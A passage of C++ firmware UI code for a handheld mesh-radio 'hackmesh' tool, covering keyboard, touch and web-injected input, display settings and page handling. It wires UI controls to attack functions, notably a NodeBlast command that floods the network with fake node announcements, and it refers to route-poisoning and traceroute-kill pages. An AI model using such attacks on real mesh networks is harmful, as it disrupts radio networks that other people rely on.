    {0, 0, 0},        {0x08, 0, 0x1b},  {' ', 0, 0xAB}};
#define KB_SYM_IDX 20
#define KB_SHIFT_IDX 28
#define MOD_SHIFT 0x01
#define MOD_SYM 0x02

// Backlight level, persisted in NVS so it survives reboots.
static uint8_t s_brightness = 200;
// UI mode: Simplified (default) hides raw channel hash + key on attack/tool
// pages — the channel dropdown is enough. Advanced re-shows them. Persisted.
static bool s_advanced = false;
static bool s_locked = false;  // lock screen active (defined here so kbReadCb's '@' hotkey can gate on it)
// Auto screen-sleep: backlight off after s_sleepMs of no input (0 = never). Any
// input — encoder/keys/touch/USR button — or a notification wakes it, on the
// lock screen too. The waking input is swallowed. Persisted.
static bool s_sleepOn = true;            // auto-sleep enabled (separate from the duration)
static uint32_t s_sleepMs = 30000;       // idle timeout when enabled
static uint32_t s_lastInputMs = 0;
static bool s_asleep = false;
static volatile bool s_wakeReq = false;  // notification wake (may come from another task)
static uint32_t s_wokeGuardUntil = 0;    // brief window after wake: ignore button-holds
static void brightnessLoad() {
  Preferences p;
  if (p.begin("hm-scr", true)) {
    s_brightness = p.getUChar("bl", 200);
    s_lightTheme = p.getBool("light", false);  // before styles/splash: no dark flash
    s_bingoOn = p.getBool("bingo", false);
    s_bingoThresh = p.getInt("bingoT", -50);
    s_bingoBeacon = p.getBool("bingoB", false);
    s_bingoLowPwr = p.getBool("bingoLP", false);
    s_bingoAny = p.getBool("bingoA", false);
    s_advanced = p.getBool("adv", false);
    s_sleepOn = p.getBool("sleepon", true);  // auto-sleep enabled
    s_sleepMs = p.getUInt("sleep", 30000);   // idle timeout (ms) when enabled
    bool rel = p.getBool("relay", false);  // relay is a persisted background toggle
    p.end();
    relaySetActive(rel);  // apply after end() - relay.cpp owns the state
  }
}
static void advancedSave() {
  Preferences p;
  if (p.begin("hm-scr", false)) { p.putBool("adv", s_advanced); p.end(); }
}
static void sleepMsSave() {
  Preferences p;
  if (p.begin("hm-scr", false)) { p.putBool("sleepon", s_sleepOn); p.putUInt("sleep", s_sleepMs); p.end(); }
}
// Wake the panel (UI task only — touches the display bus via the backlight).
// Returns true if it was actually asleep, so the caller can swallow the input
// that woke it (a keypress that wakes shouldn't also register).
#if defined(KB_BL_PIN)
static uint8_t s_kbBright = 0;  // keyboard LED level (toggleKbBacklight, below)
#endif
static bool screenWake() {
  s_lastInputMs = millis();
  if (!s_asleep) return false;
  s_asleep = false;
  gfx.setBrightness(s_brightness);
#if defined(KB_BL_PIN)
  ledcWrite(KB_BL_PIN, s_kbBright);  // restore the keyboard LED (sleep killed it)
#endif
  s_wokeGuardUntil = s_lastInputMs + 1500;  // don't let the waking hold fire a long-press
  return true;
}
static void brightnessSave() {
  Preferences p;
  if (p.begin("hm-scr", false)) { p.putUChar("bl", s_brightness); p.end(); }
}
static void bingoSave() {
  Preferences p;
  if (p.begin("hm-scr", false)) { p.putBool("bingo", s_bingoOn); p.putInt("bingoT", s_bingoThresh); p.putBool("bingoB", s_bingoBeacon); p.putBool("bingoLP", s_bingoLowPwr); p.putBool("bingoA", s_bingoAny); p.end(); }
}
static void relaySave() {  // persist the relay on/off choice (survives reboot)
  Preferences p;
  if (p.begin("hm-scr", false)) { p.putBool("relay", relayActive()); p.end(); }
}
static void toggleBacklight() {
  s_brightness = s_brightness >= 200 ? 60 : (s_brightness >= 60 ? 0 : 200);  // bright->dim->off->
  gfx.setBrightness(s_brightness);
  brightnessSave();
}
// Keyboard LED backlight - KB_BL_PIN, LEDC PWM like the factory. Only boards
// with KB_BL_PIN in board.h (T-Pager: GPIO46) get this; on the T-Deck GPIO46 is
// a strapping pin and the keyboard has its own MCU-driven backlight.
#if defined(KB_BL_PIN)
static void kbBacklightSave() {
  Preferences p;
  if (p.begin("hm-scr", false)) { p.putUChar("kbbl", s_kbBright); p.end(); }
}
static void toggleKbBacklight() {
  s_kbBright = s_kbBright >= 200 ? 0 : (s_kbBright >= 60 ? 200 : 60);  // off->dim->bright->off
  ledcWrite(KB_BL_PIN, s_kbBright);
  kbBacklightSave();
}
#endif

// Map a keymap value to what LVGL should receive. In a text field printable
// chars type literally; elsewhere hjkl act as vim-style navigation.
static uint32_t translateKey(unsigned char val, bool typing) {
  switch (val) {
    case 0:    return 0;
    case 0x0d: return typing ? LV_KEY_NEXT : LV_KEY_ENTER;  // SELECT
    case 0x09: return LV_KEY_NEXT;                          // TAB
    case 0x08: return typing ? LV_KEY_BACKSPACE : LV_KEY_ESC;
    case 0x1b: return LV_KEY_ESC;
    case 0xAB: toggleBacklight(); return 0;    // screen brightness (SYM+space)
    default:
      if (val < 0x20 || val >= 0x7f) return 0;
      if (typing) return val;  // insert the character
      switch (val) {           // navigation when not editing text
        case 'h': return LV_KEY_LEFT;
        case 'j': return LV_KEY_NEXT;
        case 'k': return LV_KEY_PREV;
        case 'l': return LV_KEY_RIGHT;
        default:  return 0;
      }
  }
}

static uint32_t kbKey = 0;
static bool kbPressed = false;
static uint8_t kbMod = 0;   // latched modifier layer: SHIFT / SYM (T-Pager only)
static bool backReq = false;  // Backspace pressed outside a text field -> menu
// Focus as seen by the KEYBOARD indev: while a modal/lock screen is up the
// indevs are bound to s_modalGroup/s_lockGroup, so `group` (the page) is stale
// and typing/back decisions must read the indev's CURRENT group.
static lv_obj_t *kbFocused() {
  lv_group_t *g = (s_kbIndev && s_kbIndev->group) ? s_kbIndev->group : group;
  return g ? lv_group_get_focused(g) : nullptr;
}
// Is a dropdown list open in the keyboard indev's current group? While one is,
// Backspace must close the LIST (ESC — the dropdown handles it, and the indev
// also maps ESC to CANCEL), not tear the whole page down via backReq (which
// would lose half-filled form fields). Same open-scan as encReadCb.
static bool kbDropdownOpen() {
  lv_group_t *g = (s_kbIndev && s_kbIndev->group) ? s_kbIndev->group : group;
  if (!g) return false;
  for (lv_obj_t *o = (lv_obj_t *)_lv_ll_get_head(&g->obj_ll); o;
       o = (lv_obj_t *)_lv_ll_get_next(&g->obj_ll, o))
    if (lv_obj_check_type(o, &lv_dropdown_class) && lv_dropdown_is_open(o)) return true;
  return false;
}
// Backspace ladder, middle step: after "close an open dropdown" and before
// "leave the page" — if the group is in edit-mode (encoder-clicked into a
// scrollable log like chatLog), step OUT of edit-mode first. Without this there
// is no way out of a focused log short of an undocumented long-press, and the
// key that should mean "up one level" tears down the whole page instead.
// (Textareas never reach here: typing routes Backspace to delete-char.)
static bool kbExitEditing() {
  lv_group_t *g = (s_kbIndev && s_kbIndev->group) ? s_kbIndev->group : group;
  if (g && lv_group_get_editing(g)) { lv_group_set_editing(g, false); return true; }
  return false;
}
static void updateModLbl() {  // reflect the latched keyboard modifier in the top bar
  if (!modLbl) return;
  lv_label_set_text(modLbl, kbMod == MOD_SYM ? "sym" : kbMod == MOD_SHIFT ? "CAP" : "");
}
static bool webKeyService(lv_indev_data_t *data);  // web-injected keys (defined below)
static void openQuick(lv_event_t *);  // quick-toggle menu (defined below)
#define QUICK_KEY 0x40  // '@' — T-Deck quick-menu hotkey (no dedicated button; Alt isn't
                        // exposed by the keyboard MCU, so a Sym-layer char is used instead)
#if defined(TDECK_KB_ADDR)
// T-Deck: the keyboard MCU (I2C TDECK_KB_ADDR) returns one ASCII byte per
// keypress (0 = none); shift/sym are resolved on the MCU, so no matrix/modifier
// logic here.
static void kbReadCb(lv_indev_drv_t *, lv_indev_data_t *data) {
  if (webKeyService(data)) return;  // web-injected key takes idle cycles
  Wire.requestFrom((int)TDECK_KB_ADDR, 1);
  unsigned char c = Wire.available() ? Wire.read() : 0;
  if (c && screenWake()) { kbKey = 0; kbPressed = false; data->key = 0; data->state = LV_INDEV_STATE_RELEASED; return; }  // asleep: key only wakes
  if (c) {
    if (bingoOverlay) {  // any key dismisses the BINGO overlay
      bingoTryDismiss();
      kbKey = 0;
      kbPressed = false;
    } else {
      lv_obj_t *foc = kbFocused();
      bool typing = foc && lv_obj_check_type(foc, &lv_textarea_class);
      if (!typing && c == QUICK_KEY) {  // '@' opens the quick menu (still types inside a field)
        if (!s_locked) openQuick(nullptr);
        kbKey = 0;
        kbPressed = false;
      } else if (!typing && c == 0x08 && kbDropdownOpen()) {  // Backspace closes the open list, not the page
        kbKey = LV_KEY_ESC;
        kbPressed = true;
      } else if (!typing && c == 0x08 && kbExitEditing()) {  // in a log's edit-mode: step out, don't leave
        kbKey = 0;
        kbPressed = false;
      } else if (!typing && c == 0x08) {  // Backspace outside a text field -> back to menu
        backReq = true;
        kbKey = 0;
        kbPressed = false;
      } else {
        kbKey = translateKey(c, typing);
        kbPressed = kbKey != 0;
      }
    }
  } else {
    kbPressed = false;
  }
  data->key = kbKey;
  data->state = kbPressed ? LV_INDEV_STATE_PRESSED : LV_INDEV_STATE_RELEASED;
}
#else
static bool symDown = false, symChorded = false;  // yellow hold-chord vs tap-latch
static uint8_t s_wakeKeyIdx = 0xFF;  // key whose DOWN was eaten by wake (release must go too)
static void kbReadCb(lv_indev_drv_t *, lv_indev_data_t *data) {
  if (webKeyService(data)) return;  // web-injected key takes idle cycles
  if (i2cRead(TCA8418_ADDR, 0x03) & 0x0F) {  // events pending in the FIFO
    uint8_t ev = i2cRead(TCA8418_ADDR, 0x04);
    bool down = ev & 0x80;
    uint8_t idx = (ev & 0x7F) - 1;  // key number -> keymap index
    if (down && screenWake()) {  // asleep: key only wakes; remember it so its RELEASE
      s_wakeKeyIdx = idx;        // is swallowed too (a SYM wake otherwise latches sym mode)
      kbKey = 0; kbPressed = false; data->key = 0; data->state = LV_INDEV_STATE_RELEASED; return;
    }
    if (!down && idx == s_wakeKeyIdx) {  // the release paired with a wake-swallowed down
      s_wakeKeyIdx = 0xFF;
      kbPressed = false;
    } else if (down) {
      if (bingoOverlay) {  // BINGO up: any key dismisses it; don't leak to the page behind
        bingoTryDismiss();
        kbKey = 0;
        kbPressed = false;
      } else if (idx == KB_SYM_IDX) {
        // Defer: a TAP (press+release, no key between) latches symbol mode; a HOLD
        // (yellow held while another key is pressed) is a chord (stock behaviour).
        symDown = true;
        symChorded = false;
        kbKey = 0;
        kbPressed = false;
      } else if (idx == KB_SHIFT_IDX) {
        kbMod = (kbMod == MOD_SHIFT) ? 0 : MOD_SHIFT;  // LATCH caps until toggled off
        updateModLbl();
        kbKey = 0;
        kbPressed = false;
      } else if (symDown) {  // yellow HELD + this key = a chord
        symChorded = true;
        if (idx == 25) {  // yellow + b = keyboard LED backlight (stock)
#if defined(KB_BL_PIN)
          toggleKbBacklight();
#endif
          kbKey = 0;
          kbPressed = false;
        } else {  // yellow held acts as a momentary symbol layer for other keys
          unsigned char val = idx < 31 ? kbMap[idx][2] : 0;
          lv_obj_t *foc = kbFocused();
          bool typing = foc && lv_obj_check_type(foc, &lv_textarea_class);
          kbKey = translateKey(val, typing);
          kbPressed = kbKey != 0;
        }
      } else {
        unsigned char val = idx < 31 ? kbMap[idx][kbMod % 3] : 0;  // latched layer
        lv_obj_t *foc = kbFocused();
        bool typing = foc && lv_obj_check_type(foc, &lv_textarea_class);
        if (!typing && val == 0x08 && kbDropdownOpen()) {  // Backspace closes the open list, not the page
          kbKey = LV_KEY_ESC;
          kbPressed = true;
        } else if (!typing && val == 0x08 && kbExitEditing()) {  // in a log's edit-mode: step out first
          kbKey = 0;
          kbPressed = false;
        } else if (!typing && val == 0x08) {  // Backspace outside a text field = back to menu
          backReq = true;
          kbKey = 0;
          kbPressed = false;
        } else {
          kbKey = translateKey(val, typing);
          kbPressed = kbKey != 0;
        }
      }
    } else {
      if (idx == KB_SYM_IDX) {
        symDown = false;
        if (!symChorded) {  // a clean TAP -> latch/unlatch symbol mode
          kbMod = (kbMod == MOD_SYM) ? 0 : MOD_SYM;
          updateModLbl();
        }
      }
      kbPressed = false;  // key released
    }
  }
  data->key = kbKey;
  data->state = kbPressed ? LV_INDEV_STATE_PRESSED : LV_INDEV_STATE_RELEASED;
}
#endif  // TDECK_KB_ADDR

#if defined(BOARD_HAS_GT911)
// GT911 capacitive touch -> LVGL pointer indev (tap the UI directly). Touch is
// I2C (not the shared SPI), so no spiLock needed; LovyanGFX reads the panel's
// GT911 via getTouch(). Registered as a POINTER indev alongside the trackball.
static void touchReadCb(lv_indev_drv_t *, lv_indev_data_t *data) {
  int32_t x = 0, y = 0;
  if (gfx.getTouch(&x, &y)) {
    if (screenWake()) { data->state = LV_INDEV_STATE_RELEASED; return; }  // asleep: tap only wakes
    data->state = LV_INDEV_STATE_PRESSED;
    data->point.x = x;
    data->point.y = y;
    if (bingoOverlay) bingoTryDismiss();  // tap dismisses the BINGO overlay too
  } else {
    data->state = LV_INDEV_STATE_RELEASED;
  }
}
#endif

// ---- web remote control ("touchscreen" from the dashboard) ------------------
// The web mirror (/api/screen) is paired with input injection so the browser
// drives the same LVGL UI as the physical encoder/keypad. HTTP handlers run on
// the AsyncTCP task; they only park intent in these portMUX-guarded slots. The
// LVGL indev read_cbs (UI task, pumped by lv_timer_handler in screenService)
// drain it — so injection crosses tasks/cores without ever calling LVGL off the
// UI task. Registered on every board (a no-touch T-Pager gets a pointer too).

// Tap -> synthetic pointer. A POST parks one (x,y); the read_cb replays it as a
// press then a release at the same point, so LVGL hit-tests and CLICKs the
// widget under it exactly like a real tap.
static portMUX_TYPE s_tapMux = portMUX_INITIALIZER_UNLOCKED;
static int16_t s_tapX = 0, s_tapY = 0, s_tapCurX = 0, s_tapCurY = 0;
static uint8_t s_tapPhase = 0;  // 0 idle, 1 do-press (next: release)
void screenInjectTap(int x, int y) {  // AsyncTCP task
  portENTER_CRITICAL(&s_tapMux);
  s_tapX = (int16_t)x; s_tapY = (int16_t)y; s_tapPhase = 1;
  portEXIT_CRITICAL(&s_tapMux);
}
static void webPtrReadCb(lv_indev_drv_t *, lv_indev_data_t *data) {
  portENTER_CRITICAL(&s_tapMux);
  uint8_t phase = s_tapPhase;
  if (phase == 1) { s_tapCurX = s_tapX; s_tapCurY = s_tapY; s_tapPhase = 2; }
  else if (phase == 2) s_tapPhase = 0;
  portEXIT_CRITICAL(&s_tapMux);
  data->point.x = s_tapCurX;
  data->point.y = s_tapCurY;
  if (phase == 1 && screenWake()) phase = 0;  // asleep: the tap only wakes (no click-through)
  data->state = (phase == 1) ? LV_INDEV_STATE_PRESSED : LV_INDEV_STATE_RELEASED;
  if (phase == 1 && bingoOverlay) bingoTryDismiss();  // a tap also clears the overlay
}

// Keys -> the KEYPAD indev. A small ring holds pending keys; each is delivered
// as one press->release cycle into the focused widget/group. Two channels: a
// raw LVGL keycode (arrows/nav, used verbatim) or a keymap byte (printable /
// Enter / Backspace / Esc) run through translateKey with the live typing
// context — identical to a physical key, backReq/edit-mode and all.
static portMUX_TYPE s_webKeyMux = portMUX_INITIALIZER_UNLOCKED;
struct WebKey { uint32_t code; bool raw; };
static WebKey s_webKeyQ[16];
static uint8_t s_webKeyHead = 0, s_webKeyTail = 0;
static uint32_t s_webKeyActive = 0;  // key mid press->release (0 = none)
void screenInjectKey(uint32_t code, bool raw) {  // AsyncTCP task
  portENTER_CRITICAL(&s_webKeyMux);
  uint8_t n = (uint8_t)((s_webKeyHead + 1) & 15);
  if (n != s_webKeyTail) { s_webKeyQ[s_webKeyHead] = {code, raw}; s_webKeyHead = n; }
  portEXIT_CRITICAL(&s_webKeyMux);
}
// Deliver one queued web key. Returns true (and fills data) when it owns this
// read cycle; false lets the physical keypad path run.
static bool webKeyService(lv_indev_data_t *data) {
  if (s_webKeyActive) {  // we reported PRESSED last cycle -> release it now
    data->key = s_webKeyActive;
    data->state = LV_INDEV_STATE_RELEASED;
    s_webKeyActive = 0;
    return true;
  }
  WebKey wk = {0, false};
  portENTER_CRITICAL(&s_webKeyMux);
  if (s_webKeyTail != s_webKeyHead) { wk = s_webKeyQ[s_webKeyTail]; s_webKeyTail = (uint8_t)((s_webKeyTail + 1) & 15); }
  portEXIT_CRITICAL(&s_webKeyMux);
  if (!wk.code && !wk.raw) return false;  // queue empty
  if (screenWake()) return false;  // asleep: the injected key only wakes the panel
  if (bingoOverlay) { bingoTryDismiss(); return false; }  // swallow, just clear the overlay
  uint32_t key = wk.code;
  if (!wk.raw) {  // keymap byte -> same translation as a physical press
    lv_obj_t *foc = kbFocused();
    bool typing = foc && lv_obj_check_type(foc, &lv_textarea_class);
    if (!typing && wk.code == 0x08) {
      if (kbDropdownOpen()) key = LV_KEY_ESC;  // close the open list, keep the page
      else if (kbExitEditing()) return false;  // step out of a log's edit-mode first
      else { backReq = true; return false; }   // Backspace = menu back
    } else key = translateKey((unsigned char)wk.code, typing);
  }
  if (!key) return false;  // nothing to deliver (e.g. a no-op key)
  data->key = key;
  data->state = LV_INDEV_STATE_PRESSED;
  s_webKeyActive = key;
  return true;
}

// ---- commands: the SAME CmdTypes the web/serial front-ends post -------------
// The C-side analog of client.js build.*: encode a message and post its CmdType.
// 300 B buffer: a full-size Frame (256 B payload + overhead) must fit.
template <typename T>
static void postCmd(CmdType type, const pb_msgdesc_t *fields, const T &msg) {
  uint8_t b[300];
  pb_ostream_t os = pb_ostream_from_buffer(b, sizeof(b));
  if (pb_encode(&os, fields, &msg)) controlPostBody(type, b, os.bytes_written);
}
static void cmdConfig(uint8_t region, uint8_t modem, uint8_t radio, uint8_t hop) {
  hackmesh_Config c = hackmesh_Config_init_zero;
  // Explicit presence (see proto/hackmesh.options): mark all fields present so
  // Apply-ing an all-default preset (LongFast, hop=0) still encodes verbatim
  // instead of an empty message the device can't distinguish from "unset".
  c.has_region = c.has_modem = c.has_radio = c.has_hop = true;
  c.region = region;
  c.modem = modem;
  c.radio = radio;
  c.hop = hop;
  postCmd(CMD_SET_CONFIG, hackmesh_Config_fields, c);
}
static void cmdWifi(uint8_t mode, const char *apSsid, const char *apPass, const char *ssid, const char *pass) {
  hackmesh_WifiConfig w = hackmesh_WifiConfig_init_zero;
  w.mode = (hackmesh_WifiMode)mode;
  if (apSsid) strlcpy(w.ap_ssid, apSsid, sizeof(w.ap_ssid));
  if (apPass) strlcpy(w.ap_pass, apPass, sizeof(w.ap_pass));  // empty => device keeps stored
  if (ssid) strlcpy(w.sta_ssid, ssid, sizeof(w.sta_ssid));
  if (pass) strlcpy(w.sta_pass, pass, sizeof(w.sta_pass));  // empty => device keeps stored
  postCmd(CMD_SET_WIFI, hackmesh_WifiConfig_fields, w);
}
static void cmdNodeBlast(bool stop) {
  static hackmesh_NodeBlast nb;  // ~2.6 KB - off the 8 KB UI-task stack (UI task is single-threaded)
  nb = hackmesh_NodeBlast_init_zero;
  if (stop) {
    nb.stop = true;
  } else {
    nb.names_count = 1;
    strlcpy(nb.names[0], "pager-blast", sizeof(nb.names[0]));
    nb.interval_ms = 1000;  // from=0 -> random id per frame
  }
  postCmd(CMD_NODEBLAST, hackmesh_NodeBlast_fields, nb);
}

// ---- view management: menu <-> one sub-page; group holds only what's active --
// Tear down the current sub-page + reset its transient state. ASYNC delete:
// this often runs inside a child button's own click event (a list row opening
// its editor, or a Back button), where a synchronous lv_obj_del(page) would
// free the object mid-event (use-after-free) and orphan a page over the screen.
static void killPage() {
  ddScan = nullptr;
  scanPending = false;
  logActive = false;
  s_pktsActive = false;  // Packets page torn down -> stop the deferred rebuilds
  s_pktBody = s_pktBar = nullptr;  // detail page torn down -> no in-place refresh into freed widgets
  s_hdrFocus = false;
  blastStatus = blastStartBtn = blastStopBtn = nullptr;
  trkillStatus = trkillStartBtn = trkillStopBtn = nullptr;
  swTkTraceroute = swTkRouting = swTkUnion = swTkTel = swTkPool = nullptr;
  rpStatus = nullptr;
  gaStatus = nullptr;
  sqStatus = nullptr;
  timeLbl = nullptr;
  s_timeTbl = s_netTbl = s_relayCntLbl = nullptr;
  dfRssiLbl = dfBar = dfChart = nullptr;
  dfSeries = nullptr;
  chatLog = nullptr;  // chat page torn down -> stop the screenService log poll
  covertLog = nullptr;  // covert page torn down -> same
  s_volLbl = s_brightLbl = nullptr;
  lv_group_remove_all_objs(group);
  lv_group_set_editing(group, false);  // remove_all does NOT clear editing: a page
                                       // rebuilt over an open dropdown kept the dead
                                       // edit-mode, and the wheel went nowhere
  if (page) { lv_obj_del_async(page); page = nullptr; }
}
static void showMenu() {
  s_backCb = nullptr;  // at root: Backspace has nowhere further to go
  dfSetActive(false);  // back at the main menu -> stop DF probing (no background TX)
  audioStop();         // and silence the DF tone
  killPage();
  lv_obj_add_flag(logPage, LV_OBJ_FLAG_HIDDEN);
  lv_obj_clear_flag(menuList, LV_OBJ_FLAG_HIDDEN);
  uint32_t n = lv_obj_get_child_cnt(menuList);
  for (uint32_t i = 0; i < n; i++) focusable(lv_obj_get_child(menuList, i));
  int ri = (s_rootFocus >= 0 && s_rootFocus < (int)n) ? s_rootFocus : 0;  // re-select last item
  if (n) lv_group_focus_obj(lv_obj_get_child(menuList, ri));
}
// Re-skin after a theme flip (UI task only): rebuild the shared styles from the
// new palette, re-apply the persistent top-bar/scr local colors (those were set
// once at boot and don't follow the shared styles), then land back on the menu
// so every page repaints on next open.
static void themeApply() {
  applyLvBaseTheme();  // flip the LVGL default theme's dark flag so base widgets follow
  stylesInit();
  lv_obj_t *scr = lv_scr_act();
  lv_obj_set_style_bg_color(scr, thm(C_BG), 0);
  lv_obj_set_style_text_color(titleLbl, thm(C_PINK), 0);
  lv_obj_set_style_text_color(statusLbl, thm(C_ACCENT2), 0);
  lv_obj_set_style_text_color(battLbl, thm(C_ACCENT), 0);
  lv_obj_set_style_text_color(modLbl, thm(C_WARN), 0);  // orange, like the SYM key
  showMenu();
  lv_obj_invalidate(scr);
}
static void onBack(lv_event_t *) { showMenu(); }
// Page header: the page's own title + a hairline divider - first row of every
// page. (The strip at the very top is the APP's; this is the page's - modern
// wayfinding, and a stable visual rhythm across pages.)
static void pageHeader(lv_obj_t *parent, const char *title) {
  if (!title) return;
  s_hdrFocus = true;
  lv_obj_t *l = lv_label_create(parent);
  lv_label_set_text(l, title);
  lv_obj_set_style_text_color(l, thm(C_ACCENT), 0);
  focusStop(l);  // a scroll cursor so the wheel can reach the very top
  lv_obj_t *line = lv_obj_create(parent);  // hairline divider
  lv_obj_remove_style_all(line);
  lv_obj_set_size(line, LV_PCT(100), 1);
  lv_obj_set_style_bg_color(line, thm(C_LINE), 0);
  lv_obj_set_style_bg_opa(line, LV_OPA_COVER, 0);
}
// ---- On-device node typeahead: a filter box + a results dropdown ------------
// Replaces the old node dropdowns that listed only the first 100 entries (so a
// node heard after boot, landing past the slice, was unpickable). Type a name or
// !hexid to filter the whole node DB; matches populate the dropdown and a parallel
// hits[] maps the selection back to a node number (robust if the DB reorders
// between build and pick). It composes the SAME textarea + dropdown widgets the
// other pages use, so the encoder/keyboard input path is unchanged.
#define TA_MAX_HITS 80
struct NodeTA {
  lv_obj_t *filter;
  lv_obj_t *dd;
  uint32_t *target;         // node number written on pick (0 = placeholder / none)
  const char *placeholder;  // option-0 label, or nullptr when a node is required
  void (*onPick)(uint32_t); // optional: called with the picked node on user selection (DF prefill)
  uint32_t hits[TA_MAX_HITS];
  int hitCount;
};
static NodeTA s_taPool[4];  // up to 4 pickers per page (routepoison/covert use 2)
static int s_taUsed = 0;    // reset each page build (newPage)

static lv_obj_t *newPage(const char *title) {
  s_taUsed = 0;  // hand out fresh typeahead slots for this page
  killPage();  // delete the outgoing page (async) before building the new one
  lv_obj_add_flag(menuList, LV_OBJ_FLAG_HIDDEN);
  lv_obj_add_flag(logPage, LV_OBJ_FLAG_HIDDEN);
  lv_obj_t *p = lv_obj_create(lv_scr_act());
  lv_obj_set_style_bg_color(p, thm(C_BG), 0);  // follow our palette, not just the LVGL default
  lv_obj_set_size(p, lv_obj_get_width(menuList), lv_obj_get_height(menuList));
  lv_obj_align(p, LV_ALIGN_BOTTOM_MID, 0, -2);
  lv_obj_set_flex_flow(p, LV_FLEX_FLOW_COLUMN);
#if defined(BOARD_HAS_GT911)
  lv_obj_set_style_pad_row(p, 10, 0);  // touch board: roomier gaps between rows
#else
  lv_obj_set_style_pad_row(p, 6, 0);   // even spacing between stacked controls
#endif
  lv_obj_set_scroll_dir(p, LV_DIR_VER);  // never scroll sideways (was irrecoverable)
  lv_group_remove_all_objs(group);
  pageHeader(p, title);
  return p;
}
static lv_obj_t *addBtn(lv_obj_t *parent, const char *txt, lv_event_cb_t cb) {
  lv_obj_t *b = lv_btn_create(parent);
  lv_obj_set_width(b, LV_PCT(100));  // uniform full-width controls
  lv_obj_add_style(b, &s_rowStyle, 0);  // flat list-row look (matches the root menu)
  lv_obj_set_height(b, LV_SIZE_CONTENT);
  lv_obj_t *l = lv_label_create(b);
  lv_label_set_text(l, txt);
  lv_obj_align(l, LV_ALIGN_LEFT_MID, 0, 0);  // left-aligned like a menu item
  lv_obj_add_event_cb(b, cb, LV_EVENT_CLICKED, NULL);
  focusable(b);
  return b;
}
// addBack() records the current page's Back action into s_backCb (declared up top)
// so the Backspace key mirrors the Back BUTTON (up one level) instead of jumping
// straight to the root menu.
static lv_obj_t *addBack(lv_obj_t *parent, lv_event_cb_t cb) {
  s_backCb = cb;
  return addBtn(parent, "Back", cb);
}
// A navigation submenu that IS an lv_list (icon + text rows) so it looks and
// feels exactly like the root menu, not a flex-stack of buttons. Assign the
// result to `page`; add rows with listItem(); finish with listBack().
static lv_obj_t *newListPage(const char *title) {
  killPage();
  lv_obj_add_flag(menuList, LV_OBJ_FLAG_HIDDEN);
  lv_obj_add_flag(logPage, LV_OBJ_FLAG_HIDDEN);
  lv_obj_t *p = lv_list_create(lv_scr_act());
  lv_obj_set_size(p, lv_obj_get_width(menuList), lv_obj_get_height(menuList));
  lv_obj_align(p, LV_ALIGN_BOTTOM_MID, 0, -2);
  lv_obj_set_style_pad_row(p, 4, 0);
  lv_obj_set_style_bg_opa(p, LV_OPA_TRANSP, 0);
  lv_obj_set_style_border_width(p, 0, 0);
  lv_obj_set_style_pad_all(p, 2, 0);
  lv_obj_set_scroll_dir(p, LV_DIR_VER);  // vertical only
  lv_group_remove_all_objs(group);
  if (title) {
    s_hdrFocus = true;
    focusStop(lv_list_add_text(p, title));  // the lib's section-header row, wheel-reachable
  }
  return p;
}
static lv_obj_t *listItem(lv_obj_t *list, const char *icon, const char *text, lv_event_cb_t cb) {
  lv_obj_t *mi = lv_list_add_btn(list, icon, text);  // icon + label row, like the root menu
  lv_obj_add_style(mi, &s_rowStyle, 0);
  lv_obj_add_event_cb(mi, cb, LV_EVENT_CLICKED, NULL);
  focusable(mi);
  return mi;
}
static void listBack(lv_obj_t *list, lv_event_cb_t cb) {
  s_backCb = cb;  // Backspace mirrors the Back row
  listItem(list, LV_SYMBOL_LEFT, "Back", cb);
}

// ---- confirm modal: a "are you sure?" gate for destructive/aggressive actions.
// A screen-covering overlay on the top layer that PRESERVES the page underneath
// (unlike a sub-page), captures the encoder/keypad into a temporary group, and
// absorbs touch (tap outside the card = cancel). onYes runs after the modal
// closes so it can navigate/rebuild freely.
static lv_obj_t *s_modal = nullptr;
static lv_group_t *s_modalGroup = nullptr;
static lv_event_cb_t s_modalYes = nullptr;
// Modals cover the CONTENT area only - the title strip above stays visible
// (it is the app bar, not page content). menuList is the content area's
// geometry reference (aligned bottom, H-24).
static void modalGeometry(lv_obj_t *m) {
  lv_coord_t top = menuList ? lv_obj_get_y(menuList) : 22;
  lv_obj_set_pos(m, 0, top);
  lv_obj_set_size(m, LV_PCT(100), lv_disp_get_ver_res(lv_disp_get_default()) - top);
}
static void modalClose() {
  if (!s_modal) return;
  if (s_encIndev) lv_indev_set_group(s_encIndev, group);  // restore the page's group
  if (s_kbIndev) lv_indev_set_group(s_kbIndev, group);
  lv_obj_del_async(s_modal);  // ASYNC: we're usually inside a modal button's own
                              // click event - sync delete frees it mid-dispatch and
                              // the half-dead overlay keeps painting over the title bar
  s_modal = nullptr;
  if (s_modalGroup) { lv_group_del(s_modalGroup); s_modalGroup = nullptr; }
  // The overlay lived on lv_layer_top(); on the T-Pager (LVGL 8.4, partial draw
  // buffer, non-DMA flush) deleting it leaves stale pixels where it sat - force
  // a full repaint of the screen underneath (same trick as after raw drawing).
  lv_obj_invalidate(lv_scr_act());
}
static void modalCancelCb(lv_event_t *) { modalClose(); }
static void modalYesCb(lv_event_t *) {
  lv_event_cb_t yes = s_modalYes;
  modalClose();
  if (yes) yes(nullptr);
}
static lv_obj_t *modalBtn(lv_obj_t *parent, const char *txt, lv_event_cb_t cb) {
  lv_obj_t *b = lv_btn_create(parent);
  lv_obj_set_width(b, LV_PCT(100));
  lv_obj_add_style(b, &s_rowStyle, 0);
  lv_obj_t *l = lv_label_create(b);
  lv_label_set_text(l, txt);
  lv_obj_center(l);
  lv_obj_add_event_cb(b, cb, LV_EVENT_CLICKED, NULL);
  lv_obj_add_flag(b, LV_OBJ_FLAG_SCROLL_ON_FOCUS);  // scrollable modal cards need it
  lv_obj_remove_style(b, &s_focusStyle, (lv_style_selector_t)LV_PART_ANY | LV_STATE_ANY);
  lv_obj_add_style(b, &s_focusStyle, LV_STATE_FOCUSED);
  lv_group_add_obj(s_modalGroup, b);  // modal-only group (NOT the page group)
  return b;
}
static void confirmModal(const char *msg, lv_event_cb_t onYes) {
  if (s_modal) modalClose();
  s_modalYes = onYes;
  s_modal = lv_obj_create(lv_layer_top());
  lv_obj_remove_style_all(s_modal);
  modalGeometry(s_modal);
  lv_obj_set_style_bg_color(s_modal, lv_color_hex(0x000000), 0);
  lv_obj_set_style_bg_opa(s_modal, LV_OPA_70, 0);
  lv_obj_add_flag(s_modal, LV_OBJ_FLAG_CLICKABLE);              // absorb touch (no pass-through)
  lv_obj_add_event_cb(s_modal, modalCancelCb, LV_EVENT_CLICKED, NULL);  // tap outside = cancel
  lv_obj_set_flex_flow(s_modal, LV_FLEX_FLOW_COLUMN);
